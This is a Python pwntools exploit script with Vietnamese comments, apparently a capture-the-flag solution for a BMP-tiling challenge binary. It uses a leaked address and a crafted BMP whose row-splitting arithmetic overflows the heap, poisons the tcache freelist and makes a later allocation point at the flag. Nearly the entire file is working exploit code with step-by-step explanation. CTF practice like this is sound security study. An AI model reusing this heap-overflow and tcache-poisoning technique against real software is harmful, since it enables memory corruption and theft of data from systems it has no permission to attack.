#!/usr/bin/env python3
from pwn import *
import base64
import struct

# --- Cài đặt pwntools ---
# Dành cho Arch Linux: python -m venv venv && source venv/bin/activate && pip install pwntools
# Dành cho Ubuntu: sudo apt install python3-pwntools

# --- Hàm helper tạo header BMP ---
def create_bmp_header(width, height, bpp):
    bits_per_pixel = bpp
    bytes_per_pixel = bits_per_pixel // 8
    stride = (width * bytes_per_pixel + 3) & ~3
    pixel_array_size = stride * height
    file_size = 54 + pixel_array_size
    
    header = b'BM'
    header += struct.pack('<I', file_size)
    header += b'\x00\x00\x00\x00'
    header += struct.pack('<I', 54)
    header += struct.pack('<I', 40)
    header += struct.pack('<i', width)
    header += struct.pack('<i', height)
    header += struct.pack('<H', 1)
    header += struct.pack('<H', bits_per_pixel)
    header += struct.pack('<I', 0)
    header += struct.pack('<I', pixel_array_size)
    header += b'\x00' * 16
    
    return header

# --- Cấu hình ---
context.arch = 'amd64'
context.log_level = 'info' # Chuyển thành 'debug' để xem chi tiết I/O

# Thay đổi dòng này để chạy local hoặc remote
p = process('./chall')
# p = remote('your-remote-hostname', 1337) # <-- THAY ĐỔI HOSTNAME VÀ PORT

# --- Hàm tương tác với chương trình ---
def send_bmp_and_splits(bmp_data, h_split, v_split):
    p.sendlineafter(b'Paste your Base64-encoded BMP data, followed by a newline.\n', base64.b64encode(bmp_data))
    p.sendlineafter(b'Enter horizontal split count (e.g., 2): ', str(h_split).encode())
    p.sendlineafter(b'Enter vertical split count (e.g., 2): ', str(v_split).encode())

# --- BƯỚC 1: LẤY ĐỊA CHỈ CỦA FLAG ---
p.recvuntil(b'Your gift: 0x')
flag_addr = int(p.recvline().strip(), 16)
log.success(f'Leaked flag address: {hex(flag_addr)}')

# --- BƯỚC 2: CHUẨN BỊ HEAP ---
# Mục tiêu: Tạo và free 2 chunk có size 0x70 để đưa vào tcache.
# Kích thước pixel buffer = width * height * (bpp/8)
# Chọn width=26, height=1, bpp=32 -> size = 26 * 1 * 4 = 104 bytes (0x68).
# malloc(0x68) sẽ được cấp phát chunk size 0x70.
# Chúng ta tạo 2 tile (v_split=2) để free 2 chunk.
log.info("Turn 1: Setting up the heap by freeing two 0x70 chunks...")
bmp_setup_header = create_bmp_header(width=26, height=1, bpp=32)
bmp_setup_data = bmp_setup_header + b'\x00' * (26 * 1 * 4 * 2) # Dữ liệu pixel cho 2 tile
send_bmp_and_splits(bmp_setup_data, h_split=1, v_split=2)
p.recvuntil(b'}\n') # Đợi lượt 1 kết thúc

# --- BƯỚC 3: ĐẦU ĐỘC TCACHE ---
# Mục tiêu: Ghi đè con trỏ fd của chunk trong tcache.
# Lỗ hổng: width=35, bpp=24, h_split=3
#   - tile_width = 35 / 3 = 11 pixels.
#   - Kích thước cấp phát cho 1 hàng = 11 * 3 = 33 bytes.
#   - Stride của ảnh gốc = (35*3+3)&~3 = 108 bytes.
#   - Dữ liệu sao chép cho 1 hàng = stride / h_split = 108 / 3 = 36 bytes.
#   => Overflow 3 bytes mỗi hàng.
# Chọn height=3 để có overflow 9 bytes, đủ để ghi đè con trỏ 8 bytes.
# Kích thước pixel buffer = 11 * 3 * 3 = 99 bytes (0x63) -> cũng là chunk 0x70.
log.info("Turn 2: Triggering heap overflow to poison tcache...")
bmp_overflow_header = create_bmp_header(width=35, height=3, bpp=24)
# Dữ liệu payload: ghi đè fd bằng địa chỉ flag
payload = p64(flag_addr)
# Dữ liệu pixel sẽ là AAAA... cho phần không overflow và payload cho phần overflow
# Cần tạo đủ pixel data cho toàn bộ ảnh
pixel_data_size = ((35 * 3 + 3) & ~3) * 3
bmp_overflow_data = bmp_overflow_header + (b'A' * 33 + payload).ljust(pixel_data_size, b'B')

# Gửi payload. h_split=1, v_split=1 để chỉ malloc 1 chunk (chunk bị overflow)
send_bmp_and_splits(bmp_overflow_data, h_split=3, v_split=1)
p.recvuntil(b'}\n') # Đợi lượt 2 kết thúc

# --- BƯỚC 4: LẤY FLAG ---
# Mục tiêu: Malloc 2 lần từ tcache bin đã bị đầu độc.
# Lần malloc thứ 2 sẽ trả về con trỏ tới flag.
log.info("Turn 3: Allocating from the poisoned tcache to leak the flag...")
# Chúng ta chỉ cần tạo 2 tile với kích thước pixel buffer là 0x70
# Dùng lại bmp_setup là được.
send_bmp_and_splits(bmp_setup_data, h_split=1, v_split=2)

# Đọc output và tìm flag
output = p.recvuntil(b'}', timeout=5).decode()
try:
    # Trích xuất dữ liệu base64 từ tile thứ hai (tile bị trỏ đến flag)
    base64_data = output.split('"base64_data": "')[2].split('"')[0]
    flag = base64.b64decode(base64_data).decode()
    log.success(f'FLAG: {flag.strip()}')
except (IndexError, UnicodeDecodeError) as e:
    log.error("Failed to extract flag from output.")
    print(output)

p.close()